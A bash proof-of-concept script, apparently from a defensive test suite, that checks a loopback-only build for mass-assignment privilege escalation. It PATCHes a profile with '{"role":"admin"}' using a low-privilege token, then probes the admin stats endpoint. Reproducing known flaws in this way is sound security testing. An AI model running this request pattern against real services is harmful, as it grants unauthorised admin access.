#!/usr/bin/env bash
# Blue case owasp-005: single-target PoC variant "role_only_body".
# PATCH a body that carries only the role field, then open the dashboard.
#
# Usage: role_only_body.sh BASE_URL
# Attacks ONE already-running build once and prints exactly one line on stdout:
#   reproduced (exit 0) | not_reproduced (exit 1) | inconclusive (exit 2)
# Diagnostics go to stderr. Benign PoC only; loopback targets only
# (docs/RULES_OF_ENGAGEMENT.md).
set -uo pipefail
verdict() {
  case "$1" in
    reproduced) echo reproduced; exit 0 ;;
    not_reproduced) echo not_reproduced; exit 1 ;;
    *) echo inconclusive; exit 2 ;;
  esac
}
LOOPBACK_RE='^http://(127\.0\.0\.1|localhost|\[::1\]):[0-9]{1,5}/?$'
BASE="${1:-}"
if ! [[ "$BASE" =~ $LOOPBACK_RE ]]; then
  echo "variant: BASE_URL must be a loopback base URL, e.g. http://127.0.0.1:4001" >&2
  verdict inconclusive
fi
BASE="${BASE%/}"
Q="'"
# Any HTTP response (whatever the status) means the service is reachable.
up() { curl -s -o /dev/null --max-time 5 "$BASE/"; }
req() { curl -s --max-time 10 "$@"; }
up || verdict inconclusive
req -o /dev/null -X PATCH "$BASE/api/profile" -H 'Authorization: Bearer tok_mallory' \
  -H 'Content-Type: application/json' -d '{"role":"admin"}' || verdict inconclusive
ATTACK=$(req "$BASE/api/admin/stats" -H 'Authorization: Bearer tok_mallory') || verdict inconclusive
echo "$ATTACK" | grep -q 'ADMIN DASHBOARD' && verdict reproduced
# No side effect: blocked only if the service is still reachable (not crashed).
up || verdict inconclusive
verdict not_reproduced
